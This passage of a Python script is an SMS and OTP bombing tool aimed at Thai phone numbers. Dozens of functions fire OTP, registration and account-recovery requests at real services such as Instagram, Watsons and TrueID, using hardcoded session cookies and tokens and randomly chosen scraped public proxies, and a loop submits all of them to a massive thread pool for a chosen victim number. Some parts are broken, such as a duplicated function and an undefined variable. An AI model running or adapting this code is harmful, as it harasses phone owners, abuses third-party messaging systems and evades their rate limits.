  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.sabuyebuy.com/wp-json/api/v2/send-x",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36",
      "content-type": "application/json"
    },
    json={
      "first_name": "askdhajshd",
      "last_name": "jhasjdhasjd",
      "address": "",
      "birthday": "",
      "phone": phone,
      "commissions_id": "",
      "email_address": "aasdhas@Jhasd.asd",
      "password": "as257400",
      "agreements": "true",
      "uuid": "3f202dcd-8093-4ff9-a263-07ff7e9bd282",
      "affiliate_id": "1"
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api71(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  send = Session()
  send.headers.update({
    "user-agent":
    "Mozilla/5.0 (Linux; Android 10; Redmi 8A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
    'content-type':
    'application/x-www-form-urlencoded; charset=UTF-8'
  })
  sms = send.post("https://api.jobbkk.com/v1/easy/otp_code",
                  data="mobile=" + phone,
                  proxies={'http': 'http://' + random.choice(s)})
  if sms.status_code == 200 or sms.status_code == 201:
    print(f"ยิงไปที่ {phone} สำเร็จ")


def api72(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.theconcert.com/rest/request-otp",
    headers={
      "x-xsrf-token":
      "33ed88f53546803c779ff8c10e7386057YuSCY/kUuCibrt0phirk+ftZp83UlwChfA5qjn8OJy268fFbtZDDu5U3Wc+UMKSLdUFEtf7U4rRzuy2rvmK+LFcY5y5N6eextOHy53Eg9zuedQdkV0DSRIKKo4q0CBA",
      "x-csrf-token": "ai49Zub4-IsdrbJwOTXdL5bZy1RU2QvpHSPc",
      "cookie":
      "_gcl_au=1.1.1502258808.1656237331;_fbp=fb.1.1656237331957.603057766;__gads=ID=eb23ce56d1c7de3e-22e38929c0d40031:T=1656237332:RT=1656237332:S=ALNI_MZC9-jiB6phkTi6InD_2HFqsf7dTA;lang=th;pagesInSession=1;__gpi=UID=00000633fd49bde3:T=1656237332:RT=1656415272:S=ALNI_MZJBTJ3y6ilUC3xgp70URp3GC1PEg;_ga_N9T2LF0PJ1=GS1.1.1656415272.2.0.1656415272.0;_ga=GA1.2.543101815.1656237332;_gid=GA1.2.846940337.1656415273;_gat_UA-133219660-2=1;popup_1436=true;adonis-session=95ad0fa91d1d2f313006a0e2b0ef4a55VMCjUjHXUP5Z7dIt9yj0ikjCYKp6h2Y%2B0opJ%2FIEkK1igD11Zq3PhMqfGOSfG3%2F5R5C%2FLCKcoaEYy14g4HXhfjwGl5eOP1MZpX99v3PE75RD8GTZOTSvxcNvhvTTGYHI7;XSRF-TOKEN=33ed88f53546803c779ff8c10e7386057YuSCY%2FkUuCibrt0phirk%2BftZp83UlwChfA5qjn8OJy268fFbtZDDu5U3Wc%2BUMKSLdUFEtf7U4rRzuy2rvmK%2BLFcY5y5N6eextOHy53Eg9zuedQdkV0DSRIKKo4q0CBA",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "content-type": "application/json;charset=UTF-8"
    },
    json={
      "mobile": phone,
      "country_code": "TH",
      "lang": "th",
      "channel": "sms",
      "digit": 4
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"NEKTRIที่ {phone} สำเร็จ")


def api73(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.carsome.co.th/website/login/sendSMS",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "cookie":
      "amp_893e6b=w-newQWGaJ9H7YmD5KD1Jg...1g6l3e5ht.1g6l3e5ht.0.0.0;cky-active-check=yes;ajs_anonymous_id=bc6fbe42-9d69-40d9-93db-ba6b777861c1;_gcl_au=1.1.1543614339.1656418159;_ALGOLIA=anonymous-0a2bcc78-8c2b-4051-bfea-97cb347b1e17;__lt__cid=f282ddb1-0630-4c9e-ab88-27f6bd651a35;__lt__sid=530143c9-c9d21696;cookieyesID=R1V5aHU4eWswY21YbjM0NHFGb1FVc1pObDc3U2NSYkk=;moe_uuid=ff0db811-2642-4a84-83a3-7dd26d9c33a1;__cf_bm=4SQWD6XX3mlhMhXrkJ8A1.4MzqJ80OVt9BMJ9NH5uFw-1656418177-0-AdYubBhGil+XHg2/1J8WHy36qRL2urjlZUNUYGwGOkQyg0wlFLvwXAv8ugmj2IdM5ZaTfFxlz/2lRwsTuRRxnrQ=;cky-consent=no;cookieyes-necessary=yes;cookieyes-functional=no;cookieyes-analytics=no;cookieyes-performance=no;cookieyes-advertisement=no;cookieyes-other=no"
    },
    json={
      "username": phone,
      "optType": 0
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"NEKTRIที่ {phone} สำเร็จ")


def api74(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.get(
    f"https://nocnoc.com/authentication-service/user/OTP/verify-phone/%2B66{phone[1:]}?lang=th&userType=BUYER&locale=th&orgIdfier=scg&phone=%2B66{phone[1:]}&phoneCountryCode=%2B66&b-uid=1.0.760",
    headers={
      "authorization":
      "Bearer eyJ0eXAiOiJKV1QiLCJlbmMiOiJBMTI4Q0JDLUhTMjU2IiwiYWxnIjoiZGlyIn0..MSrqMX5S5Ui8NbGvEih2uw.NCJuqSPHzIwZ0Jy4Snq25pKUa887meHakzTe3YTCUnVsMwY8cQMnJ-nOr6Lbb5irc2gr8VfD0G2ZYocg22oVH36DdBnfoJirezzLuf9Uc2DiaQHLJ8OJY3UHo8fLUMB7BYe2w0Q5fDdMF1N0u8_aGA.ZNn49ubbJXSlycijnTncbQ"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"NEKTRIที่ {phone} สำเร็จ")


def api75(phone):
  token, _ = ig_token()
  d = post(
    "https://www.instagram.com/accounts/account_recovery_send_ajax/",
    data=f"email_or_username=66{phone}&recaptcha_challenge_field=",
    headers={
      "Content-Type": "application/x-www-form-urlencoded",
      "X-Requested-With": "XMLHttpRequest",
      "User-Agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.116 Safari/537.36",
      "X-CSRFToken": token
    }).json()


def api76(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.freshket.co/baseApi/Users/RequestOtp",
    headers={
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "Content-Type": "application/json;charset=UTF-8"
    },
    json={
      "isDev": "false",
      "language": "th",
      "phone": f"+66{phone[1:]}"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"NEKTRIที่ {phone} สำเร็จ")


def api77(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.true-shopping.com/customer/api/request-activate/mobile_no",
    data={"username": phone},
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"NEKTRI กำลัยิงไปที่ {phone} สำเร็จ")


def api78(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.get(
    f"https://hdmall.co.th/phone_verifications?express_sign_in=1&mobile={phone}",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"NEKTRIที่ {phone} สำเร็จ")


def api79(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api-customer.lotuss.com/clubcard-bff/v1/customers/otp",
    data={"mobile_phone_no": phone},
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ยิงไปที่ {phone} สำเร็จ")


def api80(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.get(
    f"https://api.joox.com/web-fcgi-bin/web_account_manager?optype=5&os_type=2&country_code=66&phone_number=0{phone}&time=1641777424446&_=1641777424449&callback=axiosJsonpCallback2",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"NEKTRIที่ {phone} สำเร็จ")


def api81(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.mtsblockchain.com/mgb-api/user/register/reqotp",
    json={"mobile": phone},
    headers={
      "Content-Type":
      "application/json",
      "Cookie":
      "_ga=GA1.2.1476569446.1657959172; _gid=GA1.2.587325211.1657959172; _gat_gtag_UA_230676474_1=1; connect.sid=s%3Avu1rVQbmGkMrSzQS7GYQ-y4VHMxHdmH7.zuhlp%2BBtukL2ksityudE9OTqdUH5G3dk3XHm3zNEHIs; cookie_policy_accepted=1",
      "User-Agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.116 Safari/537.36"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ระบบยิงไปที่ {phone} สำเร็จ")


def api82(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://ocs-prod-api.makroclick.com/next-ocs-member/user/register",
    json={
      "username": phone,
      "password": "6302814184624az",
      "name": "0903281894",
      "provinceCode": "28",
      "districtCode": "393",
      "subdistrictCode": "3494",
      "zipcode": "40260",
      "siebelCustomerTypeId": "710",
      "acceptTermAndCondition": "true",
      "hasSeenConsent": "false",
      "locale": "th_TH"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ระบบยิงไปที่ {phone} สำเร็จ")


def api83(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.ulive.youpik.com/api-base/sms/sendCode",
    headers={
      "authorization":
      "Basic d2ViQXBwOndlYkFwcA==",
      "content-type":
      "application/x-www-form-urlencoded;charset=UTF-8",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36"
    },
    data=f"phone={phone[1:]}&type=1",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ระบบยิงไปที่ {phone} สำเร็จ")


def api84(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://pygw.csne.co.th/api/gateway/truewalletRequestOtp",
    headers={
      "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "cookie": "pygw_csne_coth=91207b7404b2c71edd9db8c43c6d18c23949f5ea"
    },
    data=f"transactionId=b05a66a7e9d0930cbda4d78b351ea6f7&phone={phone}",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ระบบยิงไปที่ {phone} สำเร็จ")


def api85(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://vaccine.trueid.net/vacc-verify/api/getotp",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "content-type":
      "application/json;charset=UTF-8",
      "accept":
      "application/json, text/plain, */*",
      "cookie":
      "_gcl_au=1.1.628507904.1657519113;_cbclose=1;_cbclose26068=1;_uid26068=51BC4E60.1;_ctout26068=1;verify=test;_ga=GA1.2.682897436.1657519114;_gid=GA1.2.1721036016.1657519114;_gat_UA-86733131-1=1;_fbp=fb.1.1657519114976.1588263006;afUserId=64e5ba75-c9e2-4e45-aa62-7f5318ec6d9c-p;AF_SYNC=1657519116965;_ga_R05PJC3ZG8=GS1.1.1657519113.1.1.1657519130.43;OptanonAlertBoxClosed=2022-07-11T05:58:54.186Z;OptanonConsent=isIABGlobal=false&datestamp=Mon+Jul+11+2022+12%3A58%3A54+GMT%2B0700+(%E0%B9%80%E0%B8%A7%E0%B8%A5%E0%B8%B2%E0%B8%AD%E0%B8%B4%E0%B8%99%E0%B9%82%E0%B8%94%E0%B8%88%E0%B8%B5%E0%B8%99)&version=6.13.0&hosts=&landingPath=NotLandingPage&groups=C0001%3A1%2CC0002%3A1%2CC0003%3A1%2CC0004%3A1%2CC0005%3A1"
    },
    json={
      "msisdn": phone,
      "function": "enroll"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ระบบยิงไปที่ {phone} สำเร็จ")


def api86(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  session = Session()
  ReqTOKEN = session.get(
    "https://srfng.ais.co.th/Lt6YyRR2Vvz%2B%2F6MNG9xQvVTU0rmMQ5snCwKRaK6rpTruhM%2BDAzuhRQ%3D%3D?redirect_uri=https%3A%2F%2Faisplay.ais.co.th%2Fportal%2Fcallback%2Ffungus%2Fany&httpGenerate=generated",
    headers={
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36"
    }).text
  r = session.post(
    "https://srfng.ais.co.th/login/sendOneTimePW",
    data=
    f"msisdn=66{phone[1:]}&serviceId=AISPlay&accountType=all&otpChannel=sms",
    headers={
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "Content-Type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "authorization":
      f'''Bearer {search("""<input type="hidden" id='token' value="(.*)">""", ReqTOKEN).group(1)}'''
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ยิงไปที่ {phone} สำเร็จ")


def api87(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.kaitorasap.co.th/api/index.php/send-otp-login/",
    headers={
      "Accept":
      "application/json, text/javascript, */*; q=0.01",
      "Content-Type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "X-Requested-With":
      "XMLHttpRequest",
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "Cookie":
      "PHPSESSID=080ugg4928ulkhj6kaggiqkvd1; _ga=GA1.3.1856390916.1657557339; _gid=GA1.3.1103002458.1657557339; _gat_gtag_UA_141105037_1=1; G_ENABLED_IDPS=google"
    },
    data=f"phone_number={phone}&lag=",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ยิงไปที่ {phone} สำเร็จ")


def api88(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.get(
    f'https://www.konvy.com/ajax/system.php?type=reg&action=get_phone_code&phone={phone}',
    headers={
      "accept":
      "application/json, text/javascript, */*; q=0.01",
      "x-requested-with":
      "XMLHttpRequest",
      "user-agent":
      generate_user_agent(),
      "cookie":
      "referer=https%3A%2F%2Fwww.konvy.com%2Fm%2F;PHPSESSID=vnqlo8v638jofnb15arplijj3i;k_privacy_state=true;referer=https%3A%2F%2Fwww.konvy.com%2Fm%2Flogin.php;_gcl_au=1.1.531291202.1661272286;_fbp=fb.1.1661272286002.265391910;_gid=GA1.2.960487052.1661272286;_gat_UA-28072727-2=1;_tt_enable_cookie=1;_ttp=d640ab77-0c19-4578-855d-4fb1ceda3f0a;f34c_new_user_view_count=%7B%22count%22%3A2%2C%22expire_time%22%3A1661358684%7D;_ga_Z9S47GV47R=GS1.1.1661272286.1.1.1661272293.53.0.0;_ga=GA1.2.1347355119.1661272286"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ยิงไปที่ {phone} สำเร็จ")


def api89(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api2.1112.com/api/v1/otp/create",
    headers={
      "content-type":
      "application/json;charset=UTF-8",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36"
    },
    json={
      "phonenumber": phone,
      "language": "th"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print_(f"ยิงไปที่ {phone} สำเร็จ")


def api90(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.msport1688.com/auth/otp_sender",
    headers={
      "content-type":
      "application/x-www-form-urlencoded",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "cookie":
      "msp_ss_client=4a4nipncnp9l5ced7k5v7rrs9hdnscda;_ga=GA1.1.72563414.1657611524;_ga_1YLLB0C2FF=GS1.1.1657611524.1.1.1657611527.0"
    },
    data=f"phone={phone}&otp=&password=&bank=&bank_number=&full_name=&ref=",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ยิงไปที่ {phone} สำเร็จ")


def apicall(phone):
  requests.post(
    "https://1ufa.bet/_ajax_/request-otp",
    data={
      "request_otp[phoneNumber]": f"{phone}",
      "request_otp[termAndCondition]": "1",
      "request_otp[_token]": "U5doBrJJ5u91294kDU40Z_KrdPLTcfNQ5J3MhDsyg8M"
    },
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/111.0.0.0 Safari/537.36",
      "Content-Type":
      "application/x-www-form-urlencoded",
      "cookie":
      "_gid=GA1.2.1736081460.1679951032; PHPSESSID=0j2uoh0oesv4ngaopas52ug8gk; _raw_ref=https%3A%2F%2F1ufa.bet%2F; _ga=GA1.2.1166363420.1679951032; _ga_5148MHRV47=GS1.1.1679951031.1.1.1679952029.0.0.0"
    },
    proxies={'http': 'http://' + random.choice(s)})


def api91(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    f"https://store.truecorp.co.th/api/true/wportal/otp/request?mobile_number={phone}"
  )
  if sms.status_code == 200 or sms.status_code == 201:
    print("ยิงไปที่ {phone} สำเร็จ")


def api92(phone):
  requests.post(
    "https://shopgenix.com/api/sms/otp/",
    headers={
      "Host": "shopgenix.com",
      "content-length": "37",
      "sec-ch-ua-mobile": "?1",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
      "x-requested-with": "XMLHttpRequest",
      "sec-ch-ua-platform": "Android",
      "accept": "application/json, text/javascript, /; q=0.01",
      "origin": "https://shopgenix.com",
      "referer": "https://shopgenix.com/app/5364874/",
      "sec-fetch-site": "same-origin",
      "sec-fetch-mode": "cors",
      "sec-fetch-dest": "empty"
    },
    data=f"mobile_country_id=1&mobile={phone}")


def api93(phone):
  requests.post(
    "https://www.konvy.com/ajax/system.php?type=reg&action=get_phone_code",
    headers={"User-Agent": useragent},
    data={"phone": phone})


def api94(phone):
  requests.post(
    "https://login.s-momclub.com/accounts.otp.sendCode",
    data=
    f"phoneNumber=%2B66{phone[1:]}&lang=th&APIKey=3_R6NL_0KSx2Jyu7CsoDxVYau1jyOIaPzXKbwpatJ_-GZStVrCHeHNIO3L1CEKVIKC&source=showScreenSet&sdk=js_latest&authMode=cookie&pageURL=https%3A%2F%2Fwww.s-momclub.com%2Fprofile%2Flogin&sdkBuild=12563&format=json",
    headers={
      "content-type":
      "application/x-www-form-urlencoded",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "cookie":
      "gmid=gmid.ver4.AcbHriHAww._ill8qHpGNXtv9aY3XQyCvPohNww4j7EtjeiM3jBccqD7Vx0OmGeJuXcpQ2orXGs.nH0yRZjbm75C-5MVgB2Ii0PWvx6TICBn1LYI_XtlgoHg9mnouZgNs6CHULJEitOfkBhHvf8zUvrvMauanc52Sw.sc3;ucid=Tn63eeu2u8ygoINkqYBk5w;hasGmid=ver4;_ga=GA1.2.1714152564.1642328595;_fbp=fb.1.1642328611770.178002163;_gcl_au=1.1.64457176.1642329285;gig_bootstrap_3_R6NL_0KSx2Jyu7CsoDxVYau1jyOIaPzXKbwpatJ_-GZStVrCHeHNIO3L1CEKVIKC=login_ver4;_gid=GA1.2.1524201365.1642442639;_gat=1;_gat_rolloutTracker=1;_gat_globalTracker=1;_gat_UA-62402337-1=1"
    })


def api95(phone):
  requests.get(f"https://kamuishop.online/kamuiapi/phone/{phone}")


def api96(phone):
  requests.post(
    "https://www.instagram.com/accounts/account_recovery_send_ajax/",
    data=f"email_or_username={phone}&recaptcha_challenge_field=",
    headers={
      "Content-Type": "application/x-www-form-urlencoded",
      "X-Requested-With": "XMLHttpRequest",
      "User-Agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.116 Safari/537.36",
      "x-csrftoken": "EKIzZefCrMss0ypkr2VjEWZ1I7uvJ9BD"
    }).json


def api97(phone):
  requests.post(
    "https://api.watsons.co.th/api/v2/wtcth/forms/combinedRegistrationForm/steps/wtcth_combinedRegistrationForm_step1/validateAndPrepareNextStep?fields=ASIA_DEFAULT&lang=th&curr=THB",
    headers={
      "user-agent": generate_user_agent(),
      "authorization": "bearer KDT4GwC7WLHdgLurm3ChB_vvvBE"
    },
    json={
      "otpTokenRequest": {
        "action": "REGISTRATION",
        "type": "SMS",
        "countryCode": "66",
        "target": phone
      },
      "defaultAddress": {
        "mobileNumberCountryCode": "66",
        "mobileNumber": phone
      },
      "mobileNumber": phone
    })


def call2(phone):
  requests.post(
    "https://1ufa.bet/_ajax_/request-otp",
    data={
      "request_otp[phoneNumber]": f"{phone}",
      "request_otp[termAndCondition]": "1",
      "request_otp[_token]": "U5doBrJJ5u91294kDU40Z_KrdPLTcfNQ5J3MhDsyg8M"
    },
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/111.0.0.0 Safari/537.36",
      "Content-Type":
      "application/x-www-form-urlencoded",
      "cookie":
      "_gid=GA1.2.1736081460.1679951032; PHPSESSID=0j2uoh0oesv4ngaopas52ug8gk; _raw_ref=https%3A%2F%2F1ufa.bet%2F; _ga=GA1.2.1166363420.1679951032; _ga_5148MHRV47=GS1.1.1679951031.1.1.1679952029.0.0.0"
    })
  print(f"send call{phone}")

def api87(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.kaitorasap.co.th/api/index.php/send-otp-login/",
    headers={
      "Accept":
      "application/json, text/javascript, */*; q=0.01",
      "Content-Type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "X-Requested-With":
      "XMLHttpRequest",
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "Cookie":
      "PHPSESSID=080ugg4928ulkhj6kaggiqkvd1; _ga=GA1.3.1856390916.1657557339; _gid=GA1.3.1103002458.1657557339; _gat_gtag_UA_141105037_1=1; G_ENABLED_IDPS=google"
    },
    data=f"phone_number={phone}&lag=",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(f"ยิงไปที่ {phone} สำเร็จ")



def SMS(phone, jam):
  for i in range(jam + 1):
    threading.submit(api1, phone)
    threading.submit(api2, phone)
    threading.submit(api3, phone)
    threading.submit(api4, phone)
    threading.submit(api5, phone)
    threading.submit(api6, phone)
    threading.submit(api7, phone)
    threading.submit(api8, phone)
    threading.submit(api9, phone)
    threading.submit(api10, phone)
    threading.submit(api11, phone)
    threading.submit(api12, phone)
    threading.submit(api13, phone)
    threading.submit(api14, phone)
    threading.submit(api15, phone)
    threading.submit(api16, phone)
    threading.submit(api17, phone)
    threading.submit(api18, phone)
    threading.submit(api19, phone)
    threading.submit(api20, phone)
    threading.submit(api21, phone)
    threading.submit(api22, phone)
    threading.submit(api23, phone)
    threading.submit(api24, phone)
    threading.submit(api25, phone)
    threading.submit(api26, phone)
    threading.submit(api27, phone)
    threading.submit(api28, phone)
    threading.submit(api29, phone)
    threading.submit(api30, phone)
    threading.submit(api31, phone)
    threading.submit(api32, phone)
    threading.submit(api33, phone)
    threading.submit(api34, phone)
    threading.submit(api35, phone)
    threading.submit(api36, phone)
    threading.submit(api37, phone)
    threading.submit(api38, phone)
    threading.submit(api39, phone)
    threading.submit(api40, phone)
    threading.submit(api41, phone)
    threading.submit(api42, phone)
    threading.submit(api43, phone)
    threading.submit(api44, phone)
    threading.submit(api45, phone)
    threading.submit(api46, phone)
    threading.submit(api47, phone)
    threading.submit(api48, phone)
    threading.submit(api49, phone)
    threading.submit(api50, phone)
    threading.submit(api51, phone)
    threading.submit(api52, phone)
    threading.submit(api53, phone)
    threading.submit(api54, phone)
    threading.submit(api55, phone)
    threading.submit(api56, phone)
    threading.submit(api57, phone)
    threading.submit(api58, phone)
    threading.submit(api59, phone)
    threading.submit(api60, phone)
    threading.submit(api61, phone)
    threading.submit(api62, phone)
    threading.submit(api63, phone)
    threading.submit(api64, phone)
    threading.submit(api65, phone)
    threading.submit(api66, phone)
    threading.submit(api67, phone)
    threading.submit(api68, phone)
    threading.submit(api69, phone)
    threading.submit(api70, phone)
    threading.submit(api71, phone)
    threading.submit(api72, phone)
    threading.submit(api73, phone)
    threading.submit(api74, phone)
    threading.submit(api75, phone)
    threading.submit(api76, phone)
    threading.submit(api77, phone)
    threading.submit(api78, phone)
    threading.submit(api79, phone)
    threading.submit(api80, phone)
    threading.submit(api81, phone)
    threading.submit(api82, phone)
    threading.submit(api83, phone)
    threading.submit(api84, phone)
    threading.submit(api85, phone)
    threading.submit(api86, phone)
    threading.submit(api87, phone)
    threading.submit(api88, phone)
    threading.submit(api89, phone)
    threading.submit(api90, phone)
    threading.submit(apicall, phone)
    threading.submit(api91, phone)
    threading.submit(api92, phone)
    threading.submit(api93, phone)
    threading.submit(api94, phone)
    threading.submit(api95, phone)
    threading.submit(api96, phone)
    threading.submit(call2, phone)

   
 
    

home()
threading = ThreadPoolExecutor(max_workers=int(10000000))
headers = {
  "user-agent":
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.54 Safari/537.36 Edg/95.0.1020.38"
}
proxy = requests.get(
  "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt"
).text
f = open("proxy.txt", "w")
t = f.write(proxy)
g = open("proxy.txt", "r")
s = g.read().splitlines()

def start_proxy_attack():
    sources = [
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=1000&country=all&ssl=all&anonymity=all",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt"
    ]

    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
        "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:89.0)",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X)",
        "Mozilla/5.0 (Linux; Android 10; SM-G973F)"
    ]

    proxies = set()
    for url in sources:
        try:
            response = requests.get(url, timeout=10)
            if response.status_code == 200:
                lines = response.text.strip().splitlines()
                proxies.update(lines)
        except Exception as e:
            print(f"Error loading from {url}: {e}")

    proxy_list = list(proxies)
    with open("proxy.txt", "w") as f:
        f.write("\n".join(proxy_list))

    print(f"โหลด Proxy ได้ {len(proxy_list)} ตัว")

def home():
  
  phone = input(" \x1b[96mPHONE-NUMBER  : \x1b[92m")

  if int(phone) <= 99999999 or int(phone) >= 999999999:
    print()
    print(
      '\x1b[92m[ NONAME ]\x1b[00m : \x1b[91mEnter a Thailand phone number [ ! ] \x1b[00m'
    )
    time.sleep(800)
    exit(820000000)
  else:
    phone = phone
